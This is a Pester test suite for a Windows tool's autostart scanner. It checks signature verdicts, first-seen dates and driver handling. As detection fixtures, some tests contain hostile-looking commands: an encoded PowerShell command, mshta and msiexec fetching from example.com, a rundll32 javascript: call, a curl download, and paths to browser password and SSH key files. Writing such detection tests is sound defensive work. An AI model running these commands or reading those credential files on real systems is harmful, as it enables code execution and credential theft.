# What starts by itself (D79): which file an entry runs, whether it is signed, since when it is there. Synthetic entries and
# throw-away files; the look at the real PC is read-only and writes only into TestDrive.
$repo = Split-Path -Parent $PSScriptRoot
foreach ($m in 'Common', 'Response', 'Autostart') { Import-Module (Join-Path $repo "src\$m.psm1") -Force -DisableNameChecking }
Import-STCore
$sys = [Environment]::GetFolderPath('System'); $ps = "$sys\WindowsPowerShell\v1.0\powershell.exe"
$T0 = [datetime]::new(2026, 12, 1, 10, 0, 0, [DateTimeKind]::Utc)
$alice = 'S-1-5-21-1111111111-2222222222-3333333333-1001'

function New-E([string]$Command, [hashtable]$With = @{}) {
    $e = @{ type = 'Sign-in'; location = 'HKLM\x'; name = 'n'; title = 'n'; command = $Command; sid = ''; changedUtc = $null; files = @(); publisher = '' }
    foreach ($k in $With.Keys) { $e[$k] = $With[$k] }; return [pscustomobject]$e
}
function New-Bin([string]$Path) { New-Item -ItemType Directory -Path (Split-Path -Parent $Path) -Force | Out-Null; [IO.File]::WriteAllText($Path, 'MZ'); return $Path }
function Judge($Entry, [hashtable]$Vars = @{}) {
    $r = Resolve-STAutostartFiles $Entry -Vars $Vars; $p = [string[]]@($r.Files | ForEach-Object { $_.ToLowerInvariant() })
    $s = @{}; if ($p.Count) { $x = (New-Object SpyCut.Core.SignatureBatch (, $p)).Run(2); for ($i = 0; $i -lt $p.Count; $i++) { $s[$p[$i]] = $x[$i] } }
    return (Get-STAutostartVerdict $Entry $r $s)
}

Describe 'Autostart: is what starts signed' {
    Set-STInstallRootOverride (Join-Path $TestDrive 'pd\SpyCut')
    $exe = New-Bin "$TestDrive\a b\tool.exe"; $script = New-Bin "$TestDrive\s\run.ps1"
    It 'knows a signed program and an unsigned one' {
        $v = Judge (New-E "$sys\notepad.exe"); $v.state | Should Be 'signed'; $v.signer | Should Match 'Microsoft'
        $v = Judge (New-E "`"$exe`" /s"); $v.state | Should Be 'unsigned'; $v.file | Should Be $exe
    }
    It 'judges the script, not the signed PowerShell that runs it' {
        $v = Judge (New-E "$ps -NoProfile -File `"$script`""); $v.state | Should Be 'unsigned'; $v.file | Should Be $script
    }
    It 'does not call a signed tool signed when the command brings the code' {
        foreach ($c in "$ps -enc SQBFAFgA", "powershell.exe -c `"iex x`"", "$sys\cmd.exe /c del x", "$sys\mshta.exe http://example.com/a.hta", "$sys\rundll32.exe javascript:x", "$sys\msiexec.exe /i http://example.com/a.msi", "$sys\curl.exe -o x http://example.com") {
            "$c -> $((Judge (New-E $c)).state)" | Should Be "$c -> command"
        }
        # a signed file named along the way does not help
        (Judge (New-E "$ps -Command evil; $sys\kernel32.dll")).state | Should Be 'command'
    }
    It 'does not call a program missing that it only does not know where to find' { (Judge (New-E 'some-tool --run')).state | Should Be 'unchecked' }
    It 'takes rundll32 with a DLL of Windows for what it is' { (Judge (New-E 'rundll32.exe shell32.dll,Control_RunDLL')).state | Should Be 'signed' }
    It 'says when the file is not there, and expands the variables of the user it belongs to' {
        (Judge (New-E "`"$TestDrive\gone.exe`" -x")).state | Should Be 'missing'
        (Judge (New-E '%LOCALAPPDATA%\tool.exe') @{ LOCALAPPDATA = "$TestDrive\a b" }).file | Should Be $exe
    }
    It 'never opens a file a program is only given: reading the passwords of a browser would get SpyCut itself killed' {
        $pw = New-Bin "$TestDrive\User Data\Default\Login Data"; $key = New-Bin "$TestDrive\.ssh\id_rsa"
        foreach ($d in $pw, $key) {
            # the program is gone (in quarantine), is there, is one Windows would have to look for, and a service
            foreach ($c in "$TestDrive\gone.exe read `"$d`" 30", "`"$TestDrive\gone.exe`" `"$d`"", "`"$exe`" `"$d`"", "some-tool `"$d`"", "$ps -File `"$script`" `"$d`"") { @((Resolve-STAutostartFiles (New-E $c @{ type = 'Task' })).Files) -contains $d | Should Be $false }
            $r = Resolve-STAutostartFiles (New-E "`"$exe`" `"$d`"  [$TestDrive\s\run.ps1]" @{ type = 'Service'; files = @($script) }); $r.Files -join '|' | Should Be "$exe|$script"
        }
        $v = Judge (New-E "$TestDrive\gone.exe read `"$pw`" 30"); $v.state | Should Be 'missing'; $v.file | Should Be "$TestDrive\gone.exe"
        (Judge (New-E "$TestDrive\gone.exe `"$script`"")).file | Should Be $script          # what may run is still looked at
    }
    It 'judges a service by its DLL and a COM class without a file as not known' {
        $dll = New-Bin "$TestDrive\s\svc.dll"
        $v = Judge (New-E "$sys\svchost.exe -k netsvcs  [$dll]" @{ type = 'Service'; files = @($dll) }); $v.state | Should Be 'unsigned'; $v.file | Should Be $dll
        (Judge (New-E 'COM class {00000000-0000-0000-0000-000000000001}' @{ type = 'Task' })).state | Should Be 'unchecked'
    }
    It 'trusts the package only for a Store app in the folder of Windows' {
        (Judge (New-E $exe @{ type = 'Store app'; files = @($exe); publisher = 'CN=Contoso' })).state | Should Be 'unsigned'
    }
    It 'recognises its own tasks by exactly how they are registered' {
        $own = New-Bin (Join-Path (Get-STPaths).App 'src\Watcher.ps1')
        $v = Judge (New-E "$ps -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$own`"" @{ type = 'Task' }); $v.state | Should Be 'signed'; $v.signer | Should Be 'SpyCut'
        (Judge (New-E "$ps -NoProfile -Command evil -File `"$own`"" @{ type = 'Task' })).signer | Should Not Be 'SpyCut'
        (Judge (New-E "`"$exe`" `"$own`"")).signer | Should Not Be 'SpyCut'
    }
}

Describe 'Autostart: since when' {
    $key = Get-STAutostartKey (New-E 'C:\x\a.exe')
    function Known([hashtable]$With = @{}) {
        $k = @{ lastUtc = $T0.ToString('o'); failed = @(); sids = @($alice); entries = [pscustomobject]@{ $key = $T0.AddDays(-9).ToString('o') } }
        foreach ($x in $With.Keys) { $k[$x] = $With[$x] }; return [pscustomobject]$k
    }
    $now = $T0.AddHours(5); $none = [pscustomobject]@{}
    It 'keeps the date it noted' { Get-STAutostartSince (New-E 'x' @{ changedUtc = $T0.AddHours(1) }) $key (Known) $now $T0.AddYears(-3) | Should Be $T0.AddDays(-9) }
    It 'dates a new entry after the last look, whatever date its file claims' {
        Get-STAutostartSince (New-E 'x' @{ changedUtc = $T0.AddHours(1) }) $key (Known @{ entries = $none }) $now $T0.AddYears(-3) | Should Be $T0.AddHours(1)
        Get-STAutostartSince (New-E 'x' @{ changedUtc = $T0.AddYears(-2) }) $key (Known @{ entries = $none }) $now $T0.AddYears(-3) | Should Be $now
    }
    It 'estimates at the first look, for a user not seen before and for a type that was unreadable' {
        $e = New-E 'x' @{ changedUtc = $T0.AddDays(-1) }; $f = $T0.AddDays(-50)
        Get-STAutostartSince $e $key $null $now $f | Should Be $f
        Get-STAutostartSince (New-E 'x' @{ changedUtc = $T0.AddDays(-1); sid = 'S-1-5-21-1111111111-2222222222-3333333333-1002' }) $key (Known @{ entries = $none }) $now $f | Should Be $f
        Get-STAutostartSince $e $key (Known @{ entries = $none; failed = @('Sign-in') }) $now $f | Should Be $f
        Get-STAutostartSince (New-E 'x') $key $null $now $null | Should BeNullOrEmpty
    }
    It 'takes an update for the same entry and another program for a new one' {
        $a = Get-STAutostartKey (New-E 'C:\x\app-1.0.9\a.exe'); Get-STAutostartKey (New-E 'C:\X\app-1.2.10\a.exe') | Should Be $a
        Get-STAutostartKey (New-E 'C:\x\app-1.0.9\b.exe') | Should Not Be $a
    }
}

Describe 'Autostart: the list' {
    Set-STInstallRootOverride (Join-Path $TestDrive 'pd2\SpyCut'); New-Item -ItemType Directory -Path (Get-STPaths).Data -Force | Out-Null
    $exe = New-Bin "$TestDrive\l\tool.exe"
    function Src([object[]]$Entries, [string[]]$Failed = @(), [string[]]$Sids = @($alice)) { [pscustomobject]@{ Entries = $Entries; Failed = $Failed; Sids = $Sids } }
    It 'has nothing before the first look and survives a damaged file' {
        Read-STAutostart | Should BeNullOrEmpty
        [IO.File]::WriteAllText((Get-STAutostartPath), '{ no'); Read-STAutostart | Should BeNullOrEmpty; [IO.File]::Delete((Get-STAutostartPath))
    }
    It 'saves what it returns, and keeps the date over later looks' {
        $l = Update-STAutostart -Sources (Src @((New-E $exe), (New-E "$sys\notepad.exe" @{ name = 'w' })))
        @($l.items | ForEach-Object { $_.state }) -join ',' | Should Be 'unsigned,signed'; @($l.items | ForEach-Object { $_.windows }) -join ',' | Should Be 'False,True'
        $first = (Read-STAutostart).items[0].firstUtc; Start-Sleep -Milliseconds 30
        $l = Update-STAutostart -Sources (Src @((New-E $exe), (New-E $exe @{ name = 'new' })))
        $l.items[0].firstUtc | Should Be $first; $l.since | Should Be (Read-STAutostart).since
        ((ConvertTo-STUtcDate $l.items[1].firstUtc) -gt (ConvertTo-STUtcDate $l.since)) | Should Be $true
    }
    It 'remembers entries it cannot see right now: a user who is logged off, a list that failed' {
        $u = New-E $exe @{ location = "HKU\$alice\Run"; sid = $alice }; $t = New-E $exe @{ type = 'Task'; location = '\' }
        [void](Update-STAutostart -Sources (Src @($u, $t))); $before = (Read-STAutostart).items
        [void](Update-STAutostart -Sources (Src @() @('Task') @())); Start-Sleep -Milliseconds 30
        $after = (Update-STAutostart -Sources (Src @($u, $t))).items
        for ($i = 0; $i -lt 2; $i++) { $after[$i].firstUtc | Should Be $before[$i].firstUtc }
    }
    It 'reads this PC: every entry has a known type; what is switched off is recognised' {
        $s = Get-STAutostartSources; @($s.Entries).Count | Should BeGreaterThan 20
        @($s.Entries | Where-Object { $_.type -notin 'Sign-in', 'Startup folder', 'Service', 'Driver', 'Task', 'Store app', 'WMI' }).Count | Should Be 0
        @($s.Entries | Where-Object { $_.type -eq 'Driver' }).Count | Should BeGreaterThan 50; @($s.Failed) -contains 'Driver' | Should Be $false
    }
}

Describe 'Autostart: drivers' {
    Set-STInstallRootOverride (Join-Path $TestDrive 'pd3\SpyCut'); New-Item -ItemType Directory -Path (Get-STPaths).Data -Force | Out-Null
    $win = [Environment]::GetFolderPath('Windows')
    function New-D([string]$File, [string]$Name = 'drv') { New-E $File @{ type = 'Driver'; location = 'HKLM\SYSTEM\CurrentControlSet\Services'; name = $Name; files = @($File) } }
    function Src([object[]]$Entries, [string[]]$Failed = @()) { [pscustomobject]@{ Entries = $Entries; Failed = $Failed; Sids = @() } }
    It 'reads the paths of the kernel' {
        foreach ($c in @('', "$win\System32\drivers\x.sys"), @('system32\DRIVERS\y.sys', "$win\system32\DRIVERS\y.sys"), @('\SystemRoot\System32\drivers\y.sys', "$win\System32\drivers\y.sys"),
                       @('\??\C:\Program Files\A\y.sys', 'C:\Program Files\A\y.sys'), @('"C:\A\..\B\y.sys"', 'C:\B\y.sys'), @('%SystemRoot%\y.sys', "$win\y.sys")) { ConvertTo-STAutostartDriverPath $c[0] 'x' | Should Be $c[1] }
    }
    It 'never goes to another PC for a file' { $r = Resolve-STAutostartFiles (New-D '\\server.example.org\s\y.sys'); @($r.Files).Count | Should Be 0; $r.Missing | Should Be '' }
    It 'knows unsigned, missing, and a signed one where every program can write' {
        $f = New-Bin "$TestDrive\d\a.sys"; (Judge (New-D $f)).state | Should Be 'unsigned'; (Judge (New-D "$TestDrive\d\none.sys")).state | Should Be 'missing'
        $copy = "$TestDrive\d\null.sys"; Copy-Item "$win\System32\drivers\null.sys" $copy
        Get-STAutostartVerdict (New-D $copy) (Resolve-STAutostartFiles (New-D $copy)) @{ $copy.ToLowerInvariant() = [pscustomobject]@{ Status = 'Valid'; SignerName = 'Contoso' } } | ForEach-Object { $_.state } | Should Be 'loose'
    }
    It 'only counts the drivers of Windows' {
        $l = Update-STAutostart -Sources (Src @((New-D "$win\System32\drivers\null.sys" 'Null'), (New-D (New-Bin "$TestDrive\d\b.sys"))))
        $l.windowsDrivers | Should Be 1; @($l.items).Count | Should Be 1; $l.items[0].type | Should Be 'Driver'
    }
    It 'does not call the drivers new that were there before it looked at drivers, but a later one' {
        $T = [datetime]::new(2026, 1, 20, 0, 0, 0, [DateTimeKind]::Utc); $e = New-D 'C:\x\y.sys'; $e.changedUtc = $T.AddDays(-9); $k = Get-STAutostartKey $e
        $before = [pscustomobject]@{ entries = [pscustomobject]@{}; lastUtc = $T.AddDays(-1).ToString('o'); sids = @(); failed = @() }
        Get-STAutostartSince $e $k $before $T $null | Should Be $T.AddDays(-9)
        $before | Add-Member -NotePropertyName seen -NotePropertyValue @('Driver'); Get-STAutostartSince $e $k $before $T $null | Should Be $T
        (Read-STJson (Get-STAutostartPath)).seen -contains 'Driver' | Should Be $true
    }
    It 'takes an update in the driver store for the same driver' {
        $a = New-D 'x' 'nv'; $a.command = '\SystemRoot\System32\DriverStore\FileRepository\nv.inf_amd64_0123456789abcdef\nv.sys'; $b = New-D 'x' 'nv'; $b.command = $a.command -replace '0123456789abcdef', 'fedcba9876543210'
        Get-STAutostartKey $a | Should Be (Get-STAutostartKey $b)
    }
    It 'offers nothing that could stop Windows from starting' {
        $i = [pscustomobject]@{ type = 'Driver'; name = 'x'; location = 'x'; file = (New-Bin "$TestDrive\d\c.sys"); state = 'unsigned'; signer = ''; windows = $false; command = 'x' }
        $p = Get-STAutostartPolicy $i; $p.Folder | Should Be $true; $p.Know | Should Be $true; foreach ($x in 'Process', 'Freeze', 'Off', 'Delete') { $p.$x | Should Be $false }; $p.Why | Should Match 'driver'
    }
    It 'sees which drivers are loaded' {
        $e = [SpyCut.Core.StartEntry[]]@('Null', 'no-such-driver' | ForEach-Object { ConvertTo-STStartEntry ([pscustomobject]@{ type = 'Driver'; name = $_; state = 'signed'; file = ''; command = '' }) })
        $s = (New-Object SpyCut.Core.RunningLook (, $e)).Look(); $s[0].Running | Should Be $true; $s[1].Running | Should Be $false
    }
    Set-STInstallRootOverride (Join-Path $TestDrive 'pd2\SpyCut')
}

Describe 'Autostart: many signatures at once' {
    It 'answers like one by one, in order, and counts' {
        $p = [string[]]@("$sys\notepad.exe", (New-Bin "$TestDrive\u.exe"), "$TestDrive\gone.exe", $ps)
        $b = New-Object SpyCut.Core.SignatureBatch (, $p); $r = $b.Run(3)
        for ($i = 0; $i -lt $p.Count; $i++) { $r[$i].Status | Should Be ([SpyCut.Core.Authenticode]::Verify($p[$i]).Status) }
        $b.Done | Should Be 4; $b.Total | Should Be 4; [SpyCut.Core.SignatureBatch]::Current | Should BeNullOrEmpty
        (New-Object SpyCut.Core.SignatureBatch (, [string[]]@())).Run(4).Count | Should Be 0
    }
}
Set-STInstallRootOverride $null
